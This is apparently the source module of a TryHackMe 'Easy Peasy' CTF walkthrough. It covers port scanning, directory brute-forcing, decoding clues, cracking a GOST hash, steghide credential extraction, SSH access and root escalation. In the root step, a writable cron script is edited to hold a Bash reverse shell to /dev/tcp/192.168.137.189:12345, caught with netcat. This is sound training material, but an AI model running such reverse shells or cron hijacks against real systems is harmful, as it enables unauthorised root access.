// Easy Peasy (TryHackMe). All flags and both cracked passwords are blurred in screenshots and hidden in text.
import { term, fig, why, step, hidden } from "../helpers.mjs";

const K = { cwd: "~/Desktop/Study/THM/EasyPeasy_writeups" };                          // my machine
const B = { who: "shell", user: "boring", host: "kral4-PC", cwd: "~" };              // ssh as boring
const R = { who: "shell", prompt: "root@kral4-PC:~#", title: "reverse shell — root@kral4-PC" };

export default {
  slug: "easypeasy",
  title: "Easy Peasy",
  platform: "TryHackMe",
  diff: "easy",
  os: "Linux",
  date: "2026-11-23",
  room: "https://tryhackme.com/room/easypeasyctf",
  tools: ["nmap", "gobuster", "DevTools", "Hashes.com", "CyberChef", "john", "steghide", "Cryptii", "ssh", "netcat"],
  tags: ["web", "enumeration", "encoding", "hash-cracking", "steganography", "ssh", "cron", "reverse-shell"],
  path: ["nmap (80, 6498, 65524)", "gobuster + page source: 3 flags", "hidden directory", "john cracks a GOST hash", "steghide gives SSH creds", "SSH as boring on 6498", "writable root cron script", "root"],
  summary: "Easy Peasy is a TryHackMe machine full of small clues spread across two web servers. I followed hidden page source, decoded text and cracked a hash, which unlocked SSH credentials hidden inside an image. Once in, I found a cron script that ran as root but was writable by my user, and turned it into a root reverse shell.",
  description: "TryHackMe Easy Peasy walkthrough: web enumeration on two servers, Base64/Base62 clues, GOST hash cracking with john, steghide credentials, SSH on port 6498, and a writable root cron script.",
  banner: "/images/easypeasy/room.webp",
  sections: [
    { id: "recon", h: "Q1–Q3. Open ports, nginx version, and the highest port", body:
      step(1, "Scan all ports",
        term({ ...K, cwd: "~/Desktop/Study/THM", cmds: ["nmap -sVC -p- -T4 10.48.186.227"], mark: ["80/tcp", "6498/tcp", "65524/tcp"], out:
`Starting Nmap 7.991 ( https://nmap.org ) at 2026-11-23 12:32 +0300
Nmap scan report for 10.48.186.227
Host is up (0.060s latency).
Not shown: 65532 closed tcp ports (reset)
PORT      STATE SERVICE VERSION
80/tcp    open  http    nginx 1.16.1
| http-robots.txt: 1 disallowed entry
|_/
|_http-server-header: nginx/1.16.1
|_http-title: Welcome to nginx!
6498/tcp  open  ssh     OpenSSH 7.6p1 Ubuntu 4ubuntu0.3 (Ubuntu Linux; protocol 2.0)
| ssh-hostkey:
|   2048 30:4a:2b:22:ac:d9:56:09:f2:da:12:20:57:f4:6c:d4 (RSA)
|   256 bf:86:c9:c7:b7:ef:8c:8b:b9:94:ae:01:88:c0:85:4d (ECDSA)
|_  256 a1:72:ef:6c:81:29:13:ef:5a:6c:24:03:4c:fe:3d:0b (ED25519)
65524/tcp open  http    Apache httpd 2.4.43 ((Ubuntu))
| http-robots.txt: 1 disallowed entry
|_/
|_http-server-header: Apache/2.4.43 (Ubuntu)
|_http-title: Apache2 Debian Default Page: It works
Service Info: OS: Linux; CPE: cpe:/o:linux:linux_kernel` }) +
        "<p>Three ports are open. Nginx 1.16.1 is on 80, SSH is on the non-default port 6498, and the highest port, 65524, runs Apache. That one scan answers the first three questions.</p>")
    },

    { id: "flag1", h: "Flag 1", body:
      step(1, "Brute-force directories on port 80",
        term({ ...K, cwd: "~/Desktop/Study/THM", cmds: ["gobuster dir -u http://easypeasy.thm -w /usr/share/wordlists/dirb/common.txt"], mark: ["hidden "], out:
`===============================================================
Gobuster v3.8.2
by OJ Reeves (@TheColonial) &amp; Christian Mehlmauer (@firefart)
===============================================================
[+] Url:                     http://easypeasy.thm
[+] Method:                  GET
[+] Threads:                 10
[+] Wordlist:                /usr/share/wordlists/dirb/common.txt
[+] Negative Status codes:   404
[+] User Agent:              gobuster/3.8.2
[+] Timeout:                 10s
===============================================================
Starting gobuster in directory enumeration mode
===============================================================
hidden               (Status: 301) [Size: 169] [--&gt; http://easypeasy.thm/hidden/]
index.html           (Status: 200) [Size: 612]
robots.txt           (Status: 200) [Size: 43]` }) +
        "<p><code>/hidden</code> returns a 301 redirect.</p>") +

      step(2, "Brute-force again inside /hidden/",
        term({ ...K, cwd: "~/Desktop/Study/THM", cmds: ["gobuster dir -u http://easypeasy.thm/hidden/ -w /usr/share/wordlists/dirb/common.txt"], mark: ["whatever "], out:
`===============================================================
Gobuster v3.8.2
by OJ Reeves (@TheColonial) &amp; Christian Mehlmauer (@firefart)
===============================================================
[+] Url:                     http://easypeasy.thm/hidden/
[+] Method:                  GET
[+] Threads:                 10
[+] Wordlist:                /usr/share/wordlists/dirb/common.txt
[+] Negative Status codes:   404
[+] User Agent:              gobuster/3.8.2
[+] Timeout:                 10s
===============================================================
Starting gobuster in directory enumeration mode
===============================================================
index.html           (Status: 200) [Size: 390]
whatever             (Status: 301) [Size: 169] [--&gt; http://easypeasy.thm/hidden/whatever/]
Progress: 4613 / 4613 (100.00%)` }) +
        "<p><code>/hidden/whatever/</code> is the next level.</p>") +

      step(3, "Read the page source of /hidden/whatever/",
        "<p>The page looks like a plain background image, so I open DevTools instead of assuming there is nothing there.</p>" +
        fig("/images/easypeasy/whatever-devtools.webp", "A paragraph hidden with display: none holds a Base64 string (blurred).") +
        "<p>The paragraph is hidden with CSS, but its text is still in the source.</p>") +

      step(4, "Decode the Base64",
        term({ ...K, cmds: ["echo hidden-string | base64 -d"], out: hidden(12) }))
    },

    { id: "flag2", h: "Flag 2", body:
      step(1, "Read robots.txt on port 65524",
        "<p>I open <code>http://easypeasy.thm:65524/robots.txt</code>.</p>" +
        fig("/images/easypeasy/robots.webp", "A second User-Agent value that looks like an MD5 hash.") +
        "<p>The custom User-Agent value <code>a18672860d0510e5ab6699730763b250</code> is 32 hex characters, the shape of an MD5 hash.</p>") +

      step(2, "Look the hash up",
        "<p>I paste it into Hashes.com, which has it in its database.</p>" +
        fig("/images/easypeasy/hashes-com.webp", "Hashes.com finds the plaintext: flag 2 (blurred)."))
    },

    { id: "flag3", h: "Flag 3", body:
      step(1, "Read the Apache default page on port 65524",
        "<p>The Apache default page looks normal, but I read the configuration overview line by line.</p>" +
        fig("/images/easypeasy/apache-default.webp", "One line of the default text holds flag 3 (blurred).") +
        "<p>Flag 3 sits in the middle of the normal Apache text, where it is easy to scroll past.</p>")
    },

    { id: "hidden-dir", h: "The hidden directory", body:
      step(1, "Read the page source on port 65524",
        "<p>In DevTools, the same page has another hidden paragraph: \"its encoded with ba....\" followed by a string.</p>" +
        fig("/images/easypeasy/apache-devtools.webp", "The encoded value in the hidden paragraph.")) +

      step(2, "Decode it in CyberChef",
        "<p>Base64 gives garbage, so I try the other bases. <strong>From Base62</strong> gives a clean path.</p>" +
        fig("/images/easypeasy/cyberchef-base62.webp", "CyberChef, From Base62: the hidden directory.") +
        "<p>The hidden directory is <code>/n0th1ng3ls3m4tt3r</code>.</p>")
    },

    { id: "hash", h: "Crack the hash", body:
      step(1, "Collect the files from the hidden directory",
        "<p><code>http://easypeasy.thm:65524/n0th1ng3ls3m4tt3r/</code> shows an image of binary code, and its source holds a long hash. I save the image, the hash (in <code>hash.txt</code>) and the wordlist from the room.</p>" +
        term({ ...K, cmds: [{ c: "ls", out: "binarycodepixabay.jpg  easypeasy_1596838725703.txt  hash.txt  whatever" }] }) +
        "<p>The image, the room wordlist and <code>hash.txt</code> are ready.</p>") +

      step(2, "Crack it with john and the room's wordlist",
        term({ ...K, cmds: ["john --format=gost --wordlist=easypeasy_1596838725703.txt hash.txt"], mark: ["1g "], out:
`Using default input encoding: UTF-8
Loaded 1 password hash (gost, GOST R 34.11-94 [64/64])
Will run 16 OpenMP threads
Press 'q' or Ctrl-C to abort, 'h' for help, almost any other key for status
${hidden(16)}
1g 0:00:00:00 DONE (2026-11-23 15:06) 33.33g/s 136533p/s 136533c/s 136533C/s 123456..flash88
Use the "--show" option to display all of the cracked passwords reliably
Session completed` }) +
        "<p>The hash is <code>940d71e8655ac41efb5f8ab850668505b86dd64186a66e57d1483e7f5fe6fd81</code>. <code>--format=gost</code> tells john the hash type, so it does not waste time guessing. The cracked password is the passphrase for the image in the next step.</p>")
    },

    { id: "ssh-password", h: "The SSH password", body:
      step(1, "Extract the hidden file from the image",
        term({ ...K, mark: ["username:boring"], cmds: [{ c: "steghide extract -sf binarycodepixabay.jpg", out:
`Enter passphrase:
wrote extracted data to "secrettext.txt".` }, { c: "cat secrettext.txt", out:
`username:boring
password:
${hidden(40)}` }] }) +
        "<p>Steghide asks for a passphrase, and the password from john works. The file holds a username, <code>boring</code>, and a password written as groups of 8 binary digits.</p>" +
        why("Steganography hides data inside an ordinary file. The picture looks normal, but Steghide stored an encrypted file in it, and only the right passphrase gets it out.")) +

      step(2, "Turn the binary into text",
        "<p>In CyberChef I use <strong>From Binary</strong> with delimiter Space and byte length 8, so each group of eight bits becomes one character.</p>" +
        fig("/images/easypeasy/cyberchef-binary.webp", "From Binary: the SSH password (blurred)."))
    },

    { id: "user", h: "User flag", body:
      step(1, "SSH in on port 6498",
        term({ ...K, mark: ["boring@kral4-PC:~$ whoami"], cmds: ["ssh boring@10.48.186.227 -p 6498"], out:
`The authenticity of host '[10.48.186.227]:6498 ([10.48.186.227]:6498)' can't be established.
ED25519 key fingerprint is: SHA256:6XHUSqR7Smm/Z9qPOQEMkXuhmxFm+McHTLbLqKoNL/Q
This key is not known by any other names.
Are you sure you want to continue connecting (yes/no/[fingerprint])? yes
Warning: Permanently added '[10.48.186.227]:6498' (ED25519) to the list of known hosts.
** WARNING: connection is not using a post-quantum key exchange algorithm.
** This session may be vulnerable to "store now, decrypt later" attacks.
** The server may need to be upgraded. See https://openssh.com/pq.html
*************************************************************************
**        This connection are monitored by government offical          **
**            Please disconnect if you are not authorized              **
** A lawsuit will be filed against you if the law is not followed      **
*************************************************************************
boring@10.48.186.227's password:
You Have 1 Minute Before AC-130 Starts Firing
XXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXX
!!!!!!!!!!!!!!!!!! I WARN YOU !!!!!!!!!!!!!!!!!!!!
You Have 1 Minute Before AC-130 Starts Firing
XXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXX
!!!!!!!!!!!!!!!!!! I WARN YOU !!!!!!!!!!!!!!!!!!!!
boring@kral4-PC:~$ whoami
boring` }) +
        "<p>SSH is on 6498, not 22, so I set the port with <code>-p</code>.</p>") +

      step(2, "Read user.txt",
        term({ ...B, mark: ["Rotated"], cmds: [{ c: "ls", out: "user.txt" }, { c: "cat user.txt", out:
`User Flag But It Seems Wrong Like It\`s Rotated Or Something
${hidden(16)}` }] }) +
        "<p>The value has the shape of a flag, but the letters are shifted.</p>") +

      step(3, "Decode ROT13",
        "<p>The hint says \"rotated\", so I paste it into Cryptii with <strong>ROT13</strong>.</p>" +
        fig("/images/easypeasy/cryptii-rot13.webp", "ROT13 gives the user flag (blurred).") +
        "<p>ROT13 moves every letter 13 places. It is a letter swap, not encryption, so it needs no key.</p>")
    },

    { id: "root", h: "Root flag", body:
      step(1, "Find a writable script in /var/www",
        term({ ...B, mark: [".mysecretcronjob.sh"], cmds: [["cd /", "/etc"], ["cd var/www/", "/"], { c: "ls", cwd: "/var/www", out: "html" }, { c: "ls -la", cwd: "/var/www", out:
`total 16
drwxr-xr-x  3 root   root   4096 Jun 15  2020 .
drwxr-xr-x 14 root   root   4096 Jun 13  2020 ..
drwxr-xr-x  4 root   root   4096 Jun 15  2020 html
-rwxr-xr-x  1 boring boring   33 Jun 14  2020 .mysecretcronjob.sh` }] }) +
        "<p>The hidden file <code>.mysecretcronjob.sh</code> belongs to <code>boring</code>, so I can edit it.</p>") +

      step(2, "Read the script",
        term({ ...B, cwd: "/var/www", cmds: ["nano .mysecretcronjob.sh"] }) +
        term({ who: "shell", prompt: "", title: "nano — .mysecretcronjob.sh (before)", mark: ["run as root"], out:
`#!/bin/bash
# i will run as root` }) +
        "<p>The comment says it runs as root. A script I can edit that runs as root on a timer is the way up.</p>") +

      step(3, "Put a reverse shell in it",
        "<p>I take the Bash reverse shell from GTFOBins and change the address to my tun0 VPN IP and port 12345.</p>" +
        fig("/images/easypeasy/gtfobins-bash.webp", "GTFOBins, bash, reverse shell.") +
        term({ who: "shell", prompt: "", title: "nano — .mysecretcronjob.sh (after)", mark: ["exec bash"], out:
`#!/bin/bash
# i will run as root
bash -c 'exec bash -i &amp;&gt;/dev/tcp/192.168.137.189/12345 &lt;&amp;1'` }) +
        "<p>The edited script calls back to <code>192.168.137.189:12345</code>.</p>") +

      step(4, "Catch the root shell",
        term({ ...K, mark: ["root@kral4-PC:/var/www# whoami"], cmds: ["nc -nlvp 12345"], out:
`listening on [any] 12345 ...
connect to [192.168.137.189] from (UNKNOWN) [10.48.186.227] 53264
bash: cannot set terminal process group (2545): Inappropriate ioctl for device
bash: no job control in this shell
root@kral4-PC:/var/www# whoami
root` }) +
        "<p>The cron job connects back as root.</p>" +
        why("cron runs <code>.mysecretcronjob.sh</code> as root, but the file is owned by <code>boring</code>. Whatever I write in it runs as root on the next run, so the reverse shell opens with root rights.")) +

      step(5, "Read the hidden root flag",
        term({ ...R, mark: [".root.txt"], cmds: [{ c: "pwd", out: "/root" }, { c: "ls -la", out:
`total 40
drwx------  5 root root 4096 Jun 15  2020 .
drwxr-xr-x 23 root root 4096 Jun 15  2020 ..
-rw-------  1 root root    2 Nov 23 05:16 .bash_history
-rw-r--r--  1 root root 3136 Jun 15  2020 .bashrc
drwx------  2 root root 4096 Jun 13  2020 .cache
drwx------  3 root root 4096 Jun 13  2020 .gnupg
drwxr-xr-x  3 root root 4096 Jun 13  2020 .local
-rw-r--r--  1 root root  148 Aug 17  2015 .profile
-rw-r--r--  1 root root   39 Jun 15  2020 .root.txt
-rw-r--r--  1 root root   66 Jun 14  2020 .selected_editor` }, { c: "cat .root.txt", out: hidden(12) }] }) +
        "<p>The flag file starts with a dot, so a plain <code>ls</code> would not show it.</p>")
    }
  ]
};
